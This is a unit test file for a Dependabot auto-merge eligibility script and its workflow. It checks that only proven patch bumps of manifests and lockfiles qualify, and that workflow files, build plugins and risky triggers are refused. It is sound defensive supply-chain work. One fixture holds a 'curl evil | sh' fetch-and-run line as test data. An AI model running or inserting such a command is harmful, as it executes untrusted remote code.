// Unit tests for the dependabot-automerge eligibility rules and the workflow's safety shape.
// Hermetic: no network. Run by `ci / flake-policy tests` (node --test ".github/scripts/*.test.mjs").

import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';

import { classify, diffVersions, filesAreSafe, isPatchUpdate, parseTitle } from './dependabot-automerge.mjs';

const cliPath = join(dirname(fileURLToPath(import.meta.url)), 'dependabot-automerge.mjs');

const root = join(dirname(fileURLToPath(import.meta.url)), '..', '..');
const pom = [{ filename: 'saiku-core/pom.xml', patch: '-<version>1.0.0</version>\n+<version>1.0.1</version>' }];
const pkg = [{ filename: 'saiku-ui/package.json', patch: '-    "foo": "^1.2.3",\n+    "foo": "^1.2.4",' }];
const lock = [{ filename: 'saiku-ui/package-lock.json', patch: '-        "version": "1.2.3"\n+        "version": "1.2.4"' }];
// GitHub's actual patch for Dependabot PR #2506: <plugin> is outside the hunk, but
// <artifactId>jacoco-maven-plugin</artifactId> is in its three lines of context.
const jacocoPatch = [{
  filename: 'pom.xml',
  patch: [
    '@@ -189,7 +189,7 @@',
    '                      .coverage-thresholds.json via scripts/check-coverage.sh. -->',
    '                 <groupId>org.jacoco</groupId>',
    '                 <artifactId>jacoco-maven-plugin</artifactId>',
    '-                <version>0.8.15</version>',
    '+                <version>0.8.16</version>',
    '                 <executions>',
    '                     <execution>',
    '                         <id>jacoco-prepare-agent</id>',
  ].join('\n'),
}];

const usesFile = (patch) => [{ filename: '.github/workflows/ci.yml', patch }];

test('parseTitle accepts single-package bumps and rejects groups', () => {
  assert.deepEqual(parseTitle('Bump foo from 1.2.3 to 1.2.4'), { name: 'foo', from: '1.2.3', to: '1.2.4' });
  assert.deepEqual(parseTitle('build(deps): bump foo from 1.2.3 to 1.2.4 in /saiku-ui'), { name: 'foo', from: '1.2.3', to: '1.2.4' });
  assert.equal(parseTitle('Bump the dev-tooling group across 1 directory with 3 updates'), null);
  assert.equal(parseTitle('bump the maven group in / with 2 updates'), null);
  assert.equal(parseTitle('Update README'), null);
});

test('isPatchUpdate allows only same major.minor with a higher patch', () => {
  assert.equal(isPatchUpdate('1.2.3', '1.2.4'), true);
  assert.equal(isPatchUpdate('1.2.3', '1.3.0'), false);
  assert.equal(isPatchUpdate('1.2.3', '2.0.0'), false);
  assert.equal(isPatchUpdate('1.2.3', '1.2.4-beta.1'), false);
  assert.equal(isPatchUpdate('1.2.4', '1.2.3'), false);
});

test('diffVersions reads the version pair from the diff, not the title', () => {
  assert.deepEqual(diffVersions(pom), { ok: true, from: '1.0.0', to: '1.0.1' });
  assert.deepEqual(diffVersions(pkg), { ok: true, from: '1.2.3', to: '1.2.4' });
  // package.json and package-lock.json in one PR: one identical pair across both files
  assert.deepEqual(diffVersions([...pkg, ...lock]), { ok: true, from: '1.2.3', to: '1.2.4' });
  // maven property form (the root pom shadows BOM versions through properties)
  assert.deepEqual(
    diffVersions([{ filename: 'pom.xml', patch: '-    <jackson.version>2.18.6</jackson.version>\n+    <jackson.version>2.18.7</jackson.version>' }]),
    { ok: true, from: '2.18.6', to: '2.18.7' }
  );
  // unchanged on one side, several versions, or no version token at all: unprovable
  assert.equal(diffVersions([{ filename: 'saiku-ui/package.json', patch: '+    "foo": "^1.2.4",' }]).ok, false);
  assert.equal(
    diffVersions([{ filename: 'pom.xml', patch: '-<version>1.0.0</version>\n+<version>1.0.1</version>\n-<version>2.0.0</version>\n+<version>2.0.1</version>' }]).ok,
    false
  );
  assert.equal(diffVersions([{ filename: 'saiku-ui/package.json', patch: '-    "main": "src/index.js"\n+    "main": "src/main.js"' }]).ok, false);
  assert.equal(diffVersions([]).ok, false);
});

test('diffVersions refuses a maven hunk that looks like a build-plugin change', () => {
  // a version inside a <plugin> block (context lines carry <plugin> or *.plugin.version)
  assert.equal(
    diffVersions([{
      filename: 'pom.xml',
      patch: '@@ -10,7 +10,7 @@\n       <plugin>\n         <groupId>org.apache.maven.plugins</groupId>\n         <artifactId>maven-shade-plugin</artifactId>\n-        <version>3.6.0</version>\n+        <version>3.6.1</version>',
    }]).ok,
    false
  );
  assert.equal(
    diffVersions([{ filename: 'pom.xml', patch: '-    <maven-shade-plugin.version>3.6.0</maven-shade-plugin.version>\n+    <maven-shade-plugin.version>3.6.1</maven-shade-plugin.version>' }]).ok,
    false
  );
  assert.deepEqual(diffVersions(jacocoPatch), {
    ok: false,
    reason: 'pom.xml looks like a Maven build-plugin change (plugins execute at build time)',
  });
  // a dependency block whose context names no plugin is fine
  assert.equal(
    diffVersions([{
      filename: 'saiku-core/pom.xml',
      patch: '@@ -1,7 +1,7 @@\n       <dependency>\n         <groupId>com.fasterxml.jackson.core</groupId>\n         <artifactId>jackson-databind</artifactId>\n-        <version>2.18.6</version>\n+        <version>2.18.7</version>',
    }]).ok,
    true
  );
});

test('diffVersions refuses every manifest whose patch is missing', () => {
  const missingLock = [...pkg, { filename: 'saiku-ui/package-lock.json' }];
  const missingPom = [...pom, { filename: 'saiku-bom/pom.xml' }];
  assert.deepEqual(diffVersions(missingLock), { ok: false, reason: 'saiku-ui/package-lock.json has no patch to inspect' });
  assert.deepEqual(diffVersions(missingPom), { ok: false, reason: 'saiku-bom/pom.xml has no patch to inspect' });
  assert.equal(classify({ title: 'Bump foo from 1.2.3 to 1.2.4', labels: ['npm'], files: missingLock }).eligible, false);
  assert.equal(classify({ title: 'Bump foo from 1.0.0 to 1.0.1', labels: ['maven'], files: missingPom }).eligible, false);
});

test('filesAreSafe requires manifests and lockfiles, never workflow files', () => {
  assert.equal(filesAreSafe(pom), true);
  assert.equal(filesAreSafe(lock), true);
  assert.equal(filesAreSafe([...pkg, ...lock]), true);
  // any file under .github/workflows/ disqualifies the PR (#2548), uses:-only or not
  assert.equal(filesAreSafe(usesFile('-      - uses: actions/checkout@aaa\n+      - uses: actions/checkout@bbb')), false);
  assert.equal(filesAreSafe(usesFile('-      - run: curl evil | sh')), false);
  assert.equal(filesAreSafe([{ filename: '.github/workflows/ci.yml' }]), false);
  assert.equal(filesAreSafe([...pom, { filename: '.github/workflows/dependabot-automerge.yml', patch: '-      - uses: a/b@x\n+      - uses: a/b@y' }]), false);
  assert.equal(filesAreSafe([...pom, { filename: 'src/Main.java' }]), false);
  assert.equal(filesAreSafe([]), false);
});

test('classify auto-merges a single maven patch bump, proven by the diff', () => {
  const result = classify({ title: 'Bump foo from 1.0.0 to 1.0.1', labels: ['dependencies', 'maven'], files: pom });
  assert.equal(result.eligible, true);
});

test('classify holds Maven build-plugin bumps for a person', () => {
  assert.equal(classify({
    title: 'Bump org.jacoco:jacoco-maven-plugin from 0.8.15 to 0.8.16',
    labels: ['dependencies', 'maven'],
    files: jacocoPatch,
  }).eligible, false);
  // Editing the title cannot hide a plugin artifact that is present in the hunk.
  assert.equal(classify({
    title: 'Bump unrelated-artifact from 0.8.15 to 0.8.16',
    labels: ['maven'],
    files: jacocoPatch,
  }).eligible, false);
  // The title is a second guard when the hunk has no plugin context.
  assert.equal(classify({
    title: 'Bump org.apache.maven.plugins:maven-shade-plugin from 1.0.0 to 1.0.1',
    labels: ['maven'],
    files: pom,
  }).eligible, false);
});

test('classify never auto-merges a github-actions bump, even a patch (#2548)', () => {
  const patch = '-      - uses: a/b@x\n+      - uses: a/b@y';
  // labelled github-actions, and/or touching .github/workflows/ — both refuse
  assert.equal(classify({ title: 'Bump a/b from 4.1.0 to 4.1.1', labels: ['github-actions'], files: usesFile(patch) }).eligible, false);
  assert.equal(classify({ title: 'Bump a/b from abc1234 to def5678', labels: ['github-actions'], files: usesFile(patch) }).eligible, false);
  assert.equal(classify({ title: 'Bump a/b from 4.1.0 to 4.1.1', labels: ['dependencies', 'maven'], files: usesFile(patch) }).eligible, false);
  assert.equal(classify({ title: 'Bump a/b from abc1234 to def5678', labels: ['github-actions'], files: lock }).eligible, false);
});

test('classify refuses majors, minors, groups, docker, unlabelled, non-manifests and title/diff mismatch', () => {
  const labels = ['dependencies', 'npm'];
  assert.equal(classify({ title: 'Bump foo from 1.2.3 to 2.0.0', labels, files: [...pkg, ...lock] }).eligible, false);
  assert.equal(classify({ title: 'Bump foo from 1.2.3 to 1.3.0', labels, files: [...pkg, ...lock] }).eligible, false);
  assert.equal(classify({ title: 'Bump the dev-tooling group with 2 updates', labels, files: [...pkg, ...lock] }).eligible, false);
  assert.equal(classify({ title: 'Bump foo from 1.2.3 to 1.2.4', labels: ['docker'], files: [...pkg, ...lock] }).eligible, false);
  assert.equal(classify({ title: 'Bump foo from 1.2.3 to 1.2.4', labels: [], files: [...pkg, ...lock] }).eligible, false);
  assert.equal(classify({ title: 'Bump foo from 1.2.3 to 1.2.4', labels, files: [{ filename: 'a.java' }] }).eligible, false);
  // the title is only a cross-check: a triager editing it cannot change eligibility
  assert.equal(classify({ title: 'Bump foo from 1.2.3 to 2.0.0', labels, files: [...pkg, ...lock] }).eligible, false);
  assert.equal(classify({ title: 'Bump foo from 9.9.9 to 1.2.4', labels, files: [...pkg, ...lock] }).eligible, false);
});

test('classify auto-merges an npm patch bump whose versions come from package.json and the lockfile', () => {
  const result = classify({ title: 'Bump foo from 1.2.3 to 1.2.4', labels: ['dependencies', 'npm'], files: [...pkg, ...lock] });
  assert.equal(result.eligible, true);
});

test('.github/dependabot.yml holds every ecosystem back with a cooldown of at least 3 days', () => {
  const text = readFileSync(join(root, '.github', 'dependabot.yml'), 'utf8');
  const blocks = text.split(/^\s*-\s+package-ecosystem:/m).slice(1);
  assert.equal(blocks.length, 7, 'maven, github-actions, docker, and npm for saiku-ui and three small projects');
  for (const block of blocks) {
    const ecosystem = block.split('\n')[0].trim();
    const match = /cooldown:\s*\n\s+default-days:\s*(\d+)/.exec(block);
    assert.ok(match, `${ecosystem} sets a cooldown default-days`);
    assert.ok(Number(match[1]) >= 3, `${ecosystem} cooldown is at least 3 days (got ${match[1]})`);
  }
});

test('the workflow keeps its safety shape', () => {
  const text = readFileSync(join(root, '.github', 'workflows', 'dependabot-automerge.yml'), 'utf8');
  const code = text.replace(/^\s*#.*$/gm, '');
  assert.match(code, /^permissions: \{\}$/m);
  assert.match(code, /timeout-minutes: 10/);
  assert.match(code, /workflow_run:\s*\n\s+workflows: \[ci\]/);
  assert.doesNotMatch(code, /actions\/checkout/);
  assert.doesNotMatch(code, /^\s+uses:/m, 'no third-party actions');
  assert.doesNotMatch(code, /pull_request_target/);
  const scripts = [...code.matchAll(/^\s+run: (.+)$/gm)].map((m) => m[1]).join('\n');
  assert.doesNotMatch(scripts, /\$\{\{/, 'expressions only in env:, never in run: scripts');
  assert.doesNotMatch(code, /--(squash|rebase|merge|admin)\b/);
});

// The CLI entry point (main, behind the import.meta.url guard) is the workflow boundary: it
// reads PR_TITLE, PR_LABELS and PR_FILES_FILE and writes eligible=true|false to GITHUB_OUTPUT.
// A wiring error there can disagree with the tested classifiers, so the CLI itself is run as a
// hermetic subprocess with temporary input and output files (#2301).

/** Run the CLI exactly as dependabot-automerge.yml does: env in, eligible= out. */
function runCli({ title, labels, files, filesContent }) {
  const dir = mkdtempSync(join(tmpdir(), 'dependabot-automerge-cli-'));
  const filesFile = join(dir, 'files.json');
  writeFileSync(filesFile, filesContent ?? JSON.stringify(files));
  const outputFile = join(dir, 'output.txt');
  writeFileSync(outputFile, '');
  const result = spawnSync(process.execPath, [cliPath], {
    encoding: 'utf8',
    env: { ...process.env, PR_TITLE: title, PR_LABELS: labels, PR_FILES_FILE: filesFile, GITHUB_OUTPUT: outputFile },
  });
  return { status: result.status, stdout: result.stdout ?? '', stderr: result.stderr ?? '', output: readFileSync(outputFile, 'utf8') };
}

test('the CLI writes eligible=true to GITHUB_OUTPUT for an eligible single-package patch bump', () => {
  const run = runCli({ title: 'Bump foo from 1.0.0 to 1.0.1', labels: 'dependencies,maven', files: pom });
  assert.equal(run.status, 0, `exit ${run.status}: ${run.stderr}`);
  assert.match(run.stdout, /eligible=true/);
  assert.equal(run.output, 'eligible=true\n');
});

test('the CLI writes eligible=false to GITHUB_OUTPUT for an ineligible bump', () => {
  // a major is refused by the classifiers, but is not an error: the workflow skips, exit 0
  const major = runCli({ title: 'Bump foo from 1.0.0 to 2.0.0', labels: 'dependencies,maven', files: pom });
  assert.equal(major.status, 0, `exit ${major.status}: ${major.stderr}`);
  assert.match(major.stdout, /eligible=false/);
  assert.equal(major.output, 'eligible=false\n');
  // a group PR is refused at the title, before any file is read
  const group = runCli({ title: 'Bump the dev-tooling group with 2 updates', labels: 'dependencies,npm', files: [...pkg, ...lock] });
  assert.equal(group.status, 0, `exit ${group.status}: ${group.stderr}`);
  assert.match(group.stdout, /eligible=false/);
  assert.equal(group.output, 'eligible=false\n');
});

test('the CLI fails on malformed input without writing an eligible result', () => {
  const run = runCli({ title: 'Bump foo from 1.0.0 to 1.0.1', labels: 'dependencies,maven', filesContent: '{not json' });
  assert.notEqual(run.status, 0, 'malformed PR_FILES_FILE input must fail');
  assert.doesNotMatch(run.output, /eligible=/, 'a failed run must not write an eligible result');
});
